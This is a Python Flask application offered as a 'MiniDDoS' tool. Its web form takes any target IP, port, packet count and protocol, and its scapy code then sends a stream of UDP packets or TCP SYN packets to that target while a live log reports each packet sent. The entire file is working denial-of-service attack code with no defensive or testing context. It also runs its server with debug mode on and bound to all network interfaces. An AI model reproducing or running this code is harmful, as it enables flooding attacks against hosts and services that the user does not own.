from flask import Flask, request, jsonify, render_template, Response
from scapy.all import IP, UDP, TCP, Raw, send
from threading import Thread
from queue import Queue
import time

app = Flask(__name__)
log_queue = Queue()
attack_running = False

@app.route('/')
def index():
    return render_template("index.html")

@app.route('/data', methods=['POST'])
def start_attack():
    global attack_running

    if attack_running:
        return jsonify({"status": "error", "message": "Attack already in progress"}), 409

    data = request.get_json()
    if not data:
        return jsonify({"status": "error", "message": "No data received"}), 400

    try:
        target = data.get('target')
        port = int(data.get('port'))
        packets = int(data.get('packets'))
        protocol = data.get('protocol')
    except Exception as e:
        return jsonify({"status": "error", "message": f"Invalid input: {e}"}), 400

    # Start attack in a thread
    thread = Thread(target=attack_thread, args=(target, port, packets, protocol))
    thread.daemon = True
    thread.start()

    return jsonify({"status": "success", "message": "Attack started"}), 200

@app.route('/stream')
def stream():
    def event_stream():
        while True:
            message = log_queue.get()
            yield f"data: {message}\n\n"
            if "Attack completed" in message:
                break
    return Response(event_stream(), mimetype='text/event-stream')

def attack_thread(target, port, packets, protocol):
    global attack_running
    attack_running = True

    try:
        ip = IP(dst=target)
        payload = Raw(load="MiniDDoS Payload")

        if protocol == "UDP":
            pkt = ip / UDP(dport=port) / payload
        elif protocol == "TCP":
            pkt = ip / TCP(dport=port, flags="S") / payload
        else:
            log_queue.put("Unsupported protocol.")
            return

        log_queue.put(f"Sending {packets} {protocol} packets to {target}:{port}...")
        for i in range(1, packets + 1):
            send(pkt, verbose=False)
            log_queue.put(f"Packet {i} of {packets} sent")
            time.sleep(0.2)

        log_queue.put("Attack completed.")
    except Exception as e:
        log_queue.put(f"Error: {e}")
    finally:
        attack_running = False

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5001, debug=True)
